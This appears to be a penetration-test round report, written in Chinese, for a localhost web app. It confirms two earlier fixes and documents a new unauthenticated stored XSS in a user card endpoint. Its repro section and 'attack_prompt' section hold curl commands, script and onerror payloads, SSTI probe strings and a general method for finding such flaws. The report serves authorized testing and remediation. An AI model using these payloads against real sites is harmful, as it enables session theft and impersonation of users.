# Round 10 Attack Report

- target: http://localhost:3000
- summary: VULN-022（评论越权）与 VULN-023（CSV 公式注入）都真修好了。新增的 `GET /api/users/:id/card` 是**未认证的存储型 XSS**：它把 `username` 与 `bio` **原样拼进 HTML** 无转义——`bio`（自助 `PUT /api/users/me` 设置）落进 `<div class="bio">`，`username`（注册时设置，无任何过滤）落进 `<title>` 和 `<h1>`。攻击者把自己的 bio/username 设成 JS 载荷，再把公开卡片 URL 发给受害者即可在应用同源执行任意脚本。SSTI 不存在（`{{7*7}}` 等原样输出，未求值）。
- findings_count: 1

## Regression（Round 9→10）

| VULN | 点 | 结论 | 证据 |
|------|----|------|------|
| VULN-022 评论越权 | GET/POST /api/notes/:id/comments | ✅ fixed | 非所有者 mallory 对 victim 笔记的评论 GET/POST 均 403 |
| VULN-023 CSV 公式注入 | GET /api/notes/export.csv | ✅ fixed | `=1+1`→`'=1+1`、`@SUM(2+2)`→`'@SUM(2+2)`（前导字符已用 `'` 中和） |

## Findings

### [VULN-024] 用户主页卡片存储型 XSS（username + bio 未转义拼入 HTML，未认证公开）
- severity: high
- endpoint: GET /api/users/:id/card（无需认证）；注入源：PUT /api/users/me `{bio}` 与 POST /api/register `{username}`
- repro:
  ```bash
  # 向量 A：bio
  curl -s -X PUT http://localhost:3000/api/users/me -H 'Content-Type: application/json' -H "Authorization: Bearer $MAL" \
    -d '{"bio":"<script>alert(document.domain)</script>"}'
  curl -s http://localhost:3000/api/users/2/card       # bio 原样出现在 <div class="bio">
  # 向量 B：username（注册即可，无过滤）
  curl -s -X POST http://localhost:3000/api/register -H 'Content-Type: application/json' \
    -d '{"username":"<img src=x onerror=alert(7)>","password":"pw"}'
  curl -s http://localhost:3000/api/users/3/card       # username 原样出现在 <title> 与 <h1>
  ```
- evidence:
  - bio 向量：`<div class="bio">XSSMARK<script>alert(1)</script><img src=x onerror=alert(9)> ...</div>`（脚本/事件处理器未转义）。
  - username 向量：注册接受 `<img src=x onerror=alert(7)>` 为用户名，卡片输出 `<title><img src=x onerror=alert(7)></title>` 和 `<h1><img src=x onerror=alert(7)></h1>`（未转义，且出现两处）。
  - 响应 `Content-Type: text/html`，端点无需认证。
  - SSTI 不存在：`{{7*7}}|${7*7}|<%=7*7%>|#{7*7}` 原样输出，未求值（纯字符串拼接，非模板引擎）。
- impact: 未认证的存储型 XSS。攻击者把**自己**的 bio 或 username 设为 JS 载荷，将公开卡片 URL（`/api/users/<id>/card`）发给受害者，即在应用同源执行任意脚本：可窃取同源下 JS 可读的会话/JWT（若前端存于 localStorage/JS 可达处）、冒名操作、钓鱼/篡改页面。username 向量尤其隐蔽——注册阶段就把载荷种进了系统，且用户名在标题与正文各出现一次。
- attack_prompt: 只要有端点**返回 HTML** 且其中嵌入了用户可控字段（个人主页/卡片/预览/导出为 HTML/邮件模板/错误页回显参数），就逐个字段注入 `"><script>alert(1)</script>` 与 `<img src=x onerror=alert(1)>`，取回 HTML 看是否原样落地（未转义即存储/反射型 XSS）。**注入源要追到最上游**：不仅测「改资料」类可控字段（bio），也要测注册时就设定、平时以 JSON 安全返回、却在某个 HTML sink 被原样渲染的字段（username）——同一字段在 JSON 端点安全 ≠ 在 HTML 端点安全。顺带用 `{{7*7}}`/`${7*7}`/`<%=7*7%>`/`#{7*7}` 探 SSTI（求值成 49 即模板注入，危害升级为 RCE）。判据：HTML 响应里出现未转义的 `<`/`>`/事件属性即命中。
- status: open

## Notes for Builder
- 正例：评论访问控制（VULN-022）与 CSV 公式中和（VULN-023）都修得干净、回归通过；本轮的模板也没有引入 SSTI（表达式未被求值）。
- 问题：`/api/users/:id/card` 把 `username`、`bio` 原样插入 HTML。请对写入 HTML 上下文的所有用户可控字段做 HTML 实体转义（或用自动转义的模板引擎）；注意 `username` 这类「注册时设定、平时 JSON 返回」的字段一旦进入 HTML sink 同样需要转义，最好在注册处也约束用户名字符集。
- 说明：PoC 只改了测试账号自己的 bio、注册了一个测试用户名，未做破坏性操作；`admin/admin123` 未动。全程未读 app/ 源码、package.json、.git。
